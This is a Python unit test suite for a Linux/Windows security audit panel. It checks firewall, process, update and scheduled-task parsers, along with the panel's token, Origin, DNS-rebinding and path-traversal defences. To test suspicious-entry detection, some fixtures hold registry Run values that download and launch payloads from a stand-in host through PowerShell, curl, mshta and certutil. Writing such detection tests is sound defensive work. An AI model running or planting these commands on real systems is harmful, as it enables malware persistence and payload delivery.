"""Pruebas unitarias y de seguridad multiplataforma (Linux + Windows).

Ejecutar con:
  python3 -m unittest discover -s tests -v
"""
from __future__ import annotations

import http.client
import json
import os
import re
import shutil
import socket
import stat
import subprocess
import sys
import tempfile
import time
import unittest
from pathlib import Path
from unittest import mock

REPO_ROOT = Path(__file__).resolve().parent.parent
SRC_DIR = REPO_ROOT / "src"
if str(SRC_DIR) not in sys.path:
    sys.path.insert(0, str(SRC_DIR))

from collectors import common, linux, windows  # noqa: E402
import panel  # noqa: E402


class FakeWinregHandle:
    def __init__(self, values: list[tuple[str, str, int]]) -> None:
        self.values = values

    def __enter__(self) -> "FakeWinregHandle":
        return self

    def __exit__(self, *_exc: object) -> None:
        return None


class FakeWinregModule:
    HKEY_CURRENT_USER = 1
    HKEY_LOCAL_MACHINE = 2
    KEY_READ = 0x20019

    def __init__(self, tree: dict[tuple[int, str], list[tuple[str, str, int]]]) -> None:
        self.tree = tree
        self.opened_flags: list[int] = []

    def OpenKey(self, hive: int, subkey: str, _reserved: int, access: int) -> FakeWinregHandle:
        self.opened_flags.append(access)
        key = (hive, subkey)
        if key not in self.tree:
            raise FileNotFoundError(subkey)
        return FakeWinregHandle(self.tree[key])

    def EnumValue(self, handle: FakeWinregHandle, index: int) -> tuple[str, str, int]:
        if index >= len(handle.values):
            raise OSError("No more data")
        return handle.values[index]


class TestCommonCrossPlatform(unittest.TestCase):
    def test_native_paths_linux_and_windows(self) -> None:
        with mock.patch.dict(os.environ, {"LOCALAPPDATA": r"C:\Users\tester\AppData\Local"}, clear=False):
            os.environ.pop("LINUX_AUDIT_DIR", None)
            win_base = common.default_baseline_path("/home/tester", for_windows=True)
            win_out = common.default_output_dir("/home/tester", for_windows=True)
            self.assertTrue(win_base.endswith(os.path.join("linux-audit-panel", "baseline.json")))
            self.assertIn("AppData", win_base)
            self.assertTrue(win_out.endswith(os.path.join("linux-audit-panel", "reports")))

            lin_base = common.default_baseline_path("/home/tester", for_windows=False)
            lin_out = common.default_output_dir("/home/tester", for_windows=False)
            self.assertEqual(lin_base, "/home/tester/.config/linux-audit-panel/baseline.json")
            self.assertEqual(lin_out, "/home/tester/.local/share/linux-audit-panel")

    def test_score_matches_all_demo_snapshots(self) -> None:
        demo = json.loads((REPO_ROOT / "web" / "demo-data.json").read_text(encoding="utf-8"))
        self.assertIn("platforms", demo)
        for os_key in ("linux", "windows"):
            snaps = demo["platforms"][os_key]
            self.assertEqual(len(snaps), 6, f"Se esperaban 6 snapshots en {os_key}")
            for snap in snaps:
                d = snap["data"]
                self.assertEqual(d["os"], os_key)
                self.assertIn("os_detail", d)
                expected_score = common.compute_health_score(
                    d["findings"], d["skipped"], d["errors"]
                )
                self.assertEqual(
                    d["score"],
                    expected_score,
                    f"Score inconsistente en {snap['file']}: {d['score']} != {expected_score}",
                )


class TestWindowsCollector(unittest.TestCase):
    def test_netsh_profiles_english_and_spanish(self) -> None:
        en_out = """
Domain Profile Settings:
----------------------------------------------------------------------
State                                 ON
Firewall Policy                       BlockInbound,AllowOutbound

Private Profile Settings:
----------------------------------------------------------------------
State                                 ON
Firewall Policy                       BlockInbound,AllowOutbound

Public Profile Settings:
----------------------------------------------------------------------
State                                 OFF
Firewall Policy                       BlockInbound,AllowOutbound
"""
        fw_en = windows.parse_netsh_profiles(en_out, "ok")
        self.assertTrue(fw_en["checked"])
        self.assertEqual(fw_en["status"], "partial")
        self.assertEqual([p["state"] for p in fw_en["profiles"]], ["on", "on", "off"])
        self.assertEqual(fw_en["defaults"]["incoming"], "deny")
        self.assertEqual(fw_en["defaults"]["outgoing"], "allow")

        es_out = """
Configuración del perfil de dominio:
----------------------------------------------------------------------
Estado                                ACTIVADO
Directiva de firewall                 Bloquear entrada,Permitir salida

Configuración del perfil privado:
----------------------------------------------------------------------
Estado                                ACTIVADO
Directiva de firewall                 Bloquear entrada,Permitir salida

Configuración del perfil público:
----------------------------------------------------------------------
Estado                                ACTIVADO
Directiva de firewall                 Bloquear entrada,Permitir salida
"""
        fw_es = windows.parse_netsh_profiles(es_out, "ok")
        self.assertTrue(fw_es["checked"])
        self.assertEqual(fw_es["status"], "active")
        self.assertEqual([p["state"] for p in fw_es["profiles"]], ["on", "on", "on"])
        self.assertEqual(fw_es["defaults"]["incoming"], "deny")
        self.assertEqual(fw_es["defaults"]["outgoing"], "allow")

    def test_netsh_inbound_rules_en_and_es(self) -> None:
        rules_raw = """
Rule Name:                            Remote Desktop - User Mode (TCP-In)
----------------------------------------------------------------------
Enabled:                              Yes
Direction:                            In
Profiles:                             Private
Action:                               Allow
Protocol:                             TCP
LocalPort:                            3389
RemoteIP:                             Any

Nombre de regla:                      Regla deshabilitada
----------------------------------------------------------------------
Habilitada:                           No
Dirección:                            Entrada
Perfiles:                             Privado
Acción:                               Permitir
Protocolo:                            TCP
Puerto local:                         8080
IP remota:                            Cualquiera

Nombre de regla:                      mDNS local
----------------------------------------------------------------------
Habilitada:                           Sí
Dirección:                            Entrada
Perfiles:                             Privado
Acción:                               Permitir
Protocolo:                            UDP
Puerto local:                         5353
IP remota:                            LocalSubnet
"""
        rules, total = windows.parse_netsh_inbound_rules(rules_raw)
        self.assertEqual(total, 2)
        self.assertEqual(rules[0]["to"], "3389/TCP")
        self.assertEqual(rules[1]["to"], "5353/UDP")

    def test_tasklist_and_netstat_en_es_remote_ports(self) -> None:
        tl = (
            '"svchost.exe","1412","Services","0","24,512 K"\n'
            '"msedge.exe","4120","Console","1","245.120 KB"\n'
            '"node.exe","9412","Console","1","120,000 K"\n'
        )
        pid_map, tl_rows = windows.parse_tasklist_csv(tl)
        self.assertEqual(pid_map[1412], "svchost.exe")
        self.assertEqual(pid_map[4120], "msedge.exe")
        self.assertEqual(len(tl_rows), 3)

        ns = """
Active Connections

  Proto  Local Address          Foreign Address        State           PID
  TCP    0.0.0.0:3389           0.0.0.0:0              LISTENING       1412
  TCP    0.0.0.0:445            0.0.0.0:0              ESCUCHANDO      4
  TCP    [::]:22                [::]:0                 LISTENING       1412
  TCP    127.0.0.1:8765         0.0.0.0:0              LISTENING       9412
  TCP    192.168.1.50:54000     203.0.113.10:443       ESTABLISHED     4120
  TCP    192.168.1.50:54001     198.51.100.24:443      ESTABLECIDO     9412
  UDP    0.0.0.0:5353           *:*                                    4120
"""
        base = common.normalize_baseline({})
        lst, est = windows.parse_netstat_ano(ns, pid_map, base, panel_port=8765)
        assert lst is not None and est is not None
        remote = windows.build_remote_access_summary(lst)
        self.assertTrue(remote["rdp_listening"])
        self.assertTrue(remote["ssh_listening"])
        self.assertTrue(remote["smb_exposed"])
        # Panel port 8765 local should be expected
        p8765 = [r for r in lst if r["port"] == 8765][0]
        self.assertTrue(p8765["expected"])
        # Browser msedge:443 is known, node:443 to TEST-NET IP is unusual
        edge_conn = [c for c in est if c["proc"] == "msedge.exe"][0]
        node_conn = [c for c in est if c["proc"] == "node.exe"][0]
        self.assertTrue(edge_conn["known"])
        self.assertFalse(node_conn["known"])

    def test_registry_run_suspicious_detection_readonly(self) -> None:
        fake_reg = FakeWinregModule(
            {
                (FakeWinregModule.HKEY_CURRENT_USER, r"Software\Microsoft\Windows\CurrentVersion\Run"): [
                    ("BadPS", "powershell.exe -w hidden -enc SQBFAFgA", 1),
                    ("BadCmd", "cmd.exe /c curl https://example.invalid/a.bat > %TEMP%\\a.bat", 1),
                    ("BadMshta", "mshta.exe http://example.invalid/x.hta", 1),
                    ("BadCert", "certutil.exe -urlcache -f http://example.invalid/p.exe %TEMP%\\p.exe", 1),
                    ("BenignNew", r'"C:\Program Files\MyApp\app.exe" --tray', 1),
                ],
                (FakeWinregModule.HKEY_LOCAL_MACHINE, r"Software\Microsoft\Windows\CurrentVersion\Run"): [
                    ("SecurityHealth", r"%windir%\system32\SecurityHealthSystray.exe", 1),
                ],
            }
        )
        base = common.normalize_baseline({})
        entries = windows.collect_registry_run_entries(base, winreg_module=fake_reg)
        # Verify strictly KEY_READ was used
        self.assertTrue(all(flag == FakeWinregModule.KEY_READ for flag in fake_reg.opened_flags))
        by_name = {e["name"]: e for e in entries}
        for sus in ("BadPS", "BadCmd", "BadMshta", "BadCert"):
            self.assertTrue(by_name[sus]["suspicious"], f"{sus} debía marcarse sospechosa")
        self.assertFalse(by_name["BenignNew"]["suspicious"])
        self.assertFalse(by_name["BenignNew"]["known"])
        self.assertTrue(by_name["SecurityHealth"]["known"])

    def test_schtasks_csv_en_and_es(self) -> None:
        csv_es = (
            '"Nombre de tarea","Estado","Tarea que se ejecutará","Autor","Ejecutar como usuario"\n'
            '"\\Microsoft\\Windows\\UpdateOrchestrator\\Schedule","Listo","usoclient.exe","Microsoft","SYSTEM"\n'
            '"\\UserTools\\DisabledJob","Deshabilitado","C:\\tools\\old.exe","auditor","auditor"\n'
            '"\\UserTools\\SuspiciousJob","Listo","wscript.exe C:\\Users\\auditor\\AppData\\Local\\Temp\\run.vbs","auditor","auditor"\n'
            '"\\UserTools\\SuspiciousJob","Listo","wscript.exe C:\\Users\\auditor\\AppData\\Local\\Temp\\run.vbs","auditor","auditor"\n'
            '"\\UserTools\\NightlyBackup","Listo","C:\\Tools\\backup.exe","auditor","auditor"\n'
        )
        base = common.normalize_baseline({"windows_scheduled_tasks": ["\\UserTools\\NightlyBackup"]})
        tasks, total = windows.parse_schtasks_csv(csv_es, base)
        self.assertEqual(total, 2)
        by_name = {t["name"]: t for t in tasks}
        self.assertIn("\\UserTools\\SuspiciousJob", by_name)
        self.assertTrue(by_name["\\UserTools\\SuspiciousJob"]["suspicious"])
        self.assertIn("\\UserTools\\NightlyBackup", by_name)
        self.assertTrue(by_name["\\UserTools\\NightlyBackup"]["known"])

    def test_defender_and_winget_parsers(self) -> None:
        def_json = '{"AntivirusEnabled":true,"RealTimeProtectionEnabled":false,"AMServiceEnabled":true,"AntivirusSignatureAge":10,"QuickScanAge":3}'
        df = windows.parse_defender_json(def_json, "ok")
        self.assertTrue(df["checked"])
        self.assertFalse(df["realtime_enabled"])
        self.assertEqual(df["signature_age_days"], 10)

        wg_raw = (
            "   - \r\n"
            "Name                 Id                         Version   Available  Source\r\n"
            "---------------------------------------------------------------------------\r\n"
            "Visual Studio Code   Microsoft.VisualStudioCode 1.97.2    1.98.0     winget\r\n"
            "7-Zip                7zip.7zip                  24.08     24.09      winget\r\n"
            "2 actualizaciones disponibles.\r\n"
        )
        wg = windows.parse_winget_upgrade(wg_raw, "ok")
        self.assertTrue(wg["checked"])
        self.assertEqual(wg["upgradable"], 2)
        self.assertEqual(wg["list"][0]["name"], "Visual Studio Code")
        self.assertEqual(wg["list"][1]["new_version"], "24.09")

    def test_windows_findings_and_score(self) -> None:
        base = common.normalize_baseline({})
        findings = windows.build_findings(
            baseline=base,
            baseline_meta={"path": "x", "loaded": True, "source": "file"},
            lst=[],
            est=[],
            remote_access={
                "rdp_listening": True,
                "ssh_listening": False,
                "smb_exposed": False,
                "ports": [
                    {"port": 3389, "name": "RDP", "listening": True, "exposed_network": True, "addr": "0.0.0.0", "proc": "svchost.exe"},
                ],
            },
            firewall={
                "checked": True,
                "status": "partial",
                "profiles": [{"name": "Público", "state": "off"}],
                "defaults": {"incoming": "deny", "outgoing": "allow"},
            },
            defender={"checked": True, "antivirus_enabled": True, "realtime_enabled": False, "signature_age_days": 0},
            files_info={
                "run_entries": [
                    {"hive": "HKCU", "key": "Run", "name": "Evil", "command": "mshta http://x", "suspicious": True, "known": False}
                ],
                "autostart": [],
                "autostart_extra": [],
                "scheduled_tasks": [],
            },
            updates={"checked": False, "upgradable": None, "list": []},
            skipped=["winget upgrade (no disponible)"],
            errors=[],
        )
        altas = [f for f in findings if f["sev"] == "alta"]
        self.assertEqual(len(altas), 4)
        self.assertEqual(common.compute_status(findings, ["winget"], []), "URGENTE")

    def test_windows_run_audit_end_to_end_mocked(self) -> None:
        tmp = Path(tempfile.mkdtemp(prefix="lap-win-ut-"))
        try:
            odir = tmp / "reports"
            bpath = tmp / "baseline.json"
            bpath.write_text(json.dumps({"windows_run_entries": ["SecurityHealth"]}), encoding="utf-8")

            def fake_run(self_runner: windows.WindowsRunner, argv: list[str], **kwargs: object) -> tuple[str | None, str]:
                cmd0 = argv[0].lower()
                if cmd0 == "tasklist":
                    return '"msedge.exe","4120","Console","1","128,000 K"\n', "ok"
                if cmd0 == "netstat":
                    return (
                        "  TCP    0.0.0.0:3389           0.0.0.0:0              LISTENING       4\n"
                        "  TCP    192.168.1.10:50000     203.0.113.10:443       ESTABLISHED     4120\n"
                    ), "ok"
                if cmd0 == "sc":
                    return "SERVICE_NAME: Dhcp\nSERVICE_NAME: Dnscache\n", "ok"
                if cmd0 == "netsh" and "allprofiles" in argv:
                    return (
                        "Configuración del perfil de dominio:\nEstado                                ACTIVADO\n"
                        "Directiva de firewall                 Bloquear entrada,Permitir salida\n"
                        "Configuración del perfil privado:\nEstado                                ACTIVADO\n"
                        "Directiva de firewall                 Bloquear entrada,Permitir salida\n"
                        "Configuración del perfil público:\nEstado                                ACTIVADO\n"
                        "Directiva de firewall                 Bloquear entrada,Permitir salida\n"
                    ), "ok"
                if cmd0 == "netsh":
                    return "", "ok"
                if cmd0 == "powershell" and any("Get-MpComputerStatus" in a for a in argv):
                    return '{"AntivirusEnabled":true,"RealTimeProtectionEnabled":true,"AMServiceEnabled":true,"AntivirusSignatureAge":0,"QuickScanAge":1}', "ok"
                if cmd0 == "powershell":
                    return '[{"ProcessName":"msedge","Id":4120,"CPU":12.5,"WorkingSet64":134217728}]', "ok"
                if cmd0 == "schtasks":
                    return '"TaskName","Status","Task To Run","Author","Run As User"\n', "ok"
                return None, "skipped"

            with (
                mock.patch.object(windows.WindowsRunner, "run", fake_run),
                mock.patch.object(windows, "collect_registry_run_entries", return_value=[]),
                mock.patch.object(windows, "collect_startup_folder", return_value=([], [])),
                mock.patch.object(windows.shutil, "which", return_value=None),
            ):
                rc = windows.run_audit(baseline_path=str(bpath), output_dir=str(odir), panel_port=8765)
            self.assertEqual(rc, 0)
            rep = json.loads((odir / "latest.json").read_text(encoding="utf-8"))
            self.assertEqual(rep["os"], "windows")
            self.assertIn("os_detail", rep)
            self.assertEqual(rep["status"], "URGENTE")
            self.assertEqual(
                rep["score"],
                common.compute_health_score(rep["findings"], rep["skipped"], rep["errors"]),
            )
            self.assertTrue(rep["remote_access"]["rdp_listening"])
            self.assertTrue(any("winget" in s for s in rep["skipped"]))
            self.assertEqual(rep["firewall"]["status"], "active")
            self.assertTrue(rep["defender"]["realtime_enabled"])
        finally:
            shutil.rmtree(tmp, ignore_errors=True)


class TestLinuxCollector(unittest.TestCase):
    def test_linux_parsers_en_and_es(self) -> None:
        ufw_es = """Estado: activo
Registro: on (low)
Por defecto: denegar (entrante), permitir (saliente), desactivado (enrutado)

Hasta                      Acción      Desde
--                         ------      ----
22/tcp                     LIMIT IN    Anywhere                   # SSH
5353/udp                   ALLOW IN    192.168.1.0/24             # mDNS
"""
        u = linux.parse_ufw(ufw_es, "ok")
        self.assertEqual(u["status"], "active")
        self.assertEqual(u["defaults"]["incoming"], "deny")
        self.assertEqual(u["defaults"]["outgoing"], "allow")
        self.assertEqual(len(u["rules"]), 2)

        apt_es = "Listing...\nopenssl/noble-security 3.0.13-2 amd64 [actualizable desde: 3.0.13-1]\n"
        ap = linux.parse_apt_upgradable(apt_es)
        self.assertEqual(ap["upgradable"], 1)
        self.assertEqual(ap["list"][0]["name"], "openssl")

        f2b_raw = "Status for the jail: sshd\n|- Filter\n|  |- Currently failed:\t2\n|  |- Total failed:\t9\n`- Actions\n   |- Currently banned:\t1\n   |- Total banned:\t3\n   `- Banned IP list:\t198.51.100.5\n"
        fb = linux.parse_fail2ban(f2b_raw, "ok")
        self.assertTrue(fb["active"])
        self.assertEqual(fb["banned_ips"], ["198.51.100.5"])

    @unittest.skipIf(os.name == "nt", "Prueba end-to-end de permisos POSIX 0700/0600")
    def test_collector_isolated_mode_end_to_end(self) -> None:
        tmp = Path(tempfile.mkdtemp(prefix="lap-ut-"))
        try:
            bpath = tmp / "cfg" / "baseline.json"
            odir = tmp / "reports"
            r1 = subprocess.run(
                [sys.executable, "-I", str(SRC_DIR / "collector.py"), "--init-baseline", "--baseline", str(bpath)],
                capture_output=True, text=True, check=False,
            )
            self.assertEqual(r1.returncode, 0, r1.stderr + r1.stdout)
            self.assertEqual(stat.S_IMODE(bpath.stat().st_mode), 0o600)
            self.assertEqual(stat.S_IMODE(bpath.parent.stat().st_mode), 0o700)

            r2 = subprocess.run(
                [sys.executable, "-I", str(SRC_DIR / "collector.py"), "--baseline", str(bpath), "--output-dir", str(odir)],
                capture_output=True, text=True, check=False,
            )
            self.assertEqual(r2.returncode, 0, r2.stderr + r2.stdout)
            latest = odir / "latest.json"
            self.assertTrue(latest.exists())
            self.assertEqual(stat.S_IMODE(latest.stat().st_mode), 0o600)
            rep = json.loads(latest.read_text(encoding="utf-8"))
            self.assertEqual(rep["os"], "linux")
            self.assertIsInstance(rep["score"], int)
            self.assertTrue(0 <= rep["score"] <= 100)
            self.assertIn("os_detail", rep)
        finally:
            shutil.rmtree(tmp, ignore_errors=True)


class TestPanelHardeningAndPrivacy(unittest.TestCase):
    def test_panel_refuses_elevated_linux_and_windows(self) -> None:
        with mock.patch.object(panel, "is_elevated", return_value=True):
            with mock.patch.object(panel, "is_windows", return_value=False):
                with self.assertRaises(SystemExit) as ctx:
                    panel.main(["--demo", "--no-browser"])
                self.assertIn("root", str(ctx.exception).lower())

            with mock.patch.object(panel, "is_elevated", return_value=True):
                with mock.patch.object(panel, "is_windows", return_value=True):
                    with self.assertRaises(SystemExit) as ctx2:
                        panel.main(["--demo", "--no-browser"])
                    self.assertIn("administrador", str(ctx2.exception).lower())

    def test_panel_demo_security_and_multi_os_api(self) -> None:
        port = 18775
        srv = subprocess.Popen(
            [sys.executable, "-I", str(SRC_DIR / "panel.py"), "--demo", "--port", str(port), "--no-browser"],
            stdout=subprocess.PIPE, stderr=subprocess.PIPE, text=True,
        )
        try:
            body = ""
            resp = None
            for _ in range(30):
                conn = http.client.HTTPConnection("127.0.0.1", port, timeout=2)
                try:
                    conn.request("GET", "/", headers={"Host": f"127.0.0.1:{port}"})
                    resp = conn.getresponse()
                    body = resp.read().decode("utf-8")
                    break
                except OSError:
                    time.sleep(0.15)
                finally:
                    conn.close()
            assert resp is not None
            self.assertEqual(resp.status, 200)
            hdrs = {k.lower(): v for k, v in resp.getheaders()}
            self.assertEqual(hdrs.get("x-frame-options"), "DENY")
            self.assertEqual(hdrs.get("x-content-type-options"), "nosniff")
            self.assertEqual(hdrs.get("cache-control"), "no-store")
            self.assertNotIn("unsafe-inline", hdrs.get("content-security-policy", ""))
            m_tok = re.search(r'<meta name="audit-session-token" content="([^"]+)">', body)
            self.assertIsNotNone(m_tok)
            token = m_tok.group(1)

            def req(method: str, path: str, host: str = f"127.0.0.1:{port}", extra: dict[str, str] | None = None) -> tuple[int, bytes]:
                c = http.client.HTTPConnection("127.0.0.1", port, timeout=3)
                try:
                    h = {"Host": host}
                    if extra:
                        h.update(extra)
                    c.request(method, path, headers=h)
                    r = c.getresponse()
                    return r.status, r.read()
                finally:
                    c.close()

            # DNS rebinding, Origin, token enforcement
            self.assertEqual(req("GET", "/", host=f"evil.example:{port}")[0], 403)
            self.assertEqual(req("GET", "/api/history", extra={"X-Token": token, "Origin": "http://evil.example"})[0], 403)
            self.assertEqual(req("GET", "/api/history")[0], 403)
            self.assertEqual(req("GET", "/api/history", extra={"X-Token": "bad"})[0], 403)

            # Multi-OS demo history
            st_lin, raw_lin = req("GET", "/api/history?os=linux", extra={"X-Token": token})
            st_win, raw_win = req("GET", "/api/history?os=windows", extra={"X-Token": token})
            self.assertEqual(st_lin, 200)
            self.assertEqual(st_win, 200)
            hist_lin = json.loads(raw_lin)
            hist_win = json.loads(raw_win)
            self.assertEqual(len(hist_lin), 6)
            self.assertEqual(len(hist_win), 6)
            self.assertEqual(hist_win[0]["os"], "windows")

            # parse_qs report fetch + path traversal block
            st_rep, raw_rep = req("GET", f"/api/report?x=1&f={hist_win[0]['file']}", extra={"X-Token": token})
            self.assertEqual(st_rep, 200)
            self.assertEqual(json.loads(raw_rep)["os"], "windows")
            self.assertEqual(req("GET", "/api/report?f=../panel.py", extra={"X-Token": token})[0], 404)

            # Simulated Windows demo run
            st_run, _ = req("POST", "/api/run?os=windows", extra={"X-Token": token})
            self.assertEqual(st_run, 202)
            for _ in range(30):
                _, raw_st = req("GET", "/api/status", extra={"X-Token": token})
                if not json.loads(raw_st)["running"]:
                    break
                time.sleep(0.15)
            _, raw_win2 = req("GET", "/api/history?os=windows", extra={"X-Token": token})
            self.assertEqual(len(json.loads(raw_win2)), 7)
        finally:
            srv.terminate()
            srv.wait(timeout=5)
            if srv.stdout:
                srv.stdout.close()
            if srv.stderr:
                srv.stderr.close()

    def test_frontend_csp_and_privacy_zero_leaks(self) -> None:
        for rel in ("web/index.html", "web/styles.css", "web/app.js"):
            txt = (REPO_ROOT / rel).read_text(encoding="utf-8")
            self.assertIsNone(re.search(r'\bstyle\s*=\s*["\']', txt, re.I), f"style= inline en {rel}")
            self.assertIsNone(re.search(r'\bon(click|change|input|load|submit)\s*=\s*["\']', txt, re.I), f"on*= inline en {rel}")
            self.assertIsNone(re.search(r"https?://(cdn|fonts|unpkg|jsdelivr|cdnjs)", txt, re.I), f"CDN externo en {rel}")

        # Verify local machine username and hostname never appear in tracked files
        local_sensitive = [
            s for s in (os.environ.get("USER", ""), os.environ.get("USERNAME", ""), socket.gethostname())
            if s and len(s) >= 3
        ]
        leaks = []
        for path in sorted(REPO_ROOT.rglob("*")):
            if not path.is_file():
                continue
            rel = path.relative_to(REPO_ROOT).as_posix()
            if rel.startswith((".git/", "legacy_ref/", "__pycache__/")) or "/__pycache__/" in rel:
                continue
            txt = path.read_text(encoding="utf-8", errors="ignore")
            for needle in local_sensitive:
                if re.search(rf"(?<![a-z0-9]){re.escape(needle)}(?![a-z0-9])", txt, re.I):
                    leaks.append((rel, needle))
        self.assertEqual(leaks, [], f"Datos locales detectados en archivos rastreados: {leaks}")

        # Verify demo-data.json uses only loopback, RFC1918, link-local, or RFC 5737 TEST-NET IPs
        demo_txt = (REPO_ROOT / "web" / "demo-data.json").read_text(encoding="utf-8")
        allowed_ipv4_prefixes = ("0.0.0.0", "127.", "10.", "192.168.", "192.0.2.", "198.51.100.", "203.0.113.")
        for ip in set(re.findall(r"\b\d{1,3}(?:\.\d{1,3}){3}\b", demo_txt)):
            if re.match(r"^\d+\.\d+\.\d+\.\d+$", ip):
                # Skip version numbers like 10.0.26100 or 3.0.13
                octets = [int(x) for x in ip.split(".")]
                if any(o > 255 for o in octets):
                    continue
                if ip.startswith(("3.0.", "6.8.", "24.2.", "22.13.", "22.14.", "1.97.", "1.98.", "2.47.", "2.48.", "3.12.", "2.0.", "3.8.", "8.5.")):
                    continue
                self.assertTrue(
                    ip.startswith(allowed_ipv4_prefixes),
                    f"IP no sanitizada detectada en demo-data.json: {ip}",
                )


if __name__ == "__main__":
    unittest.main()
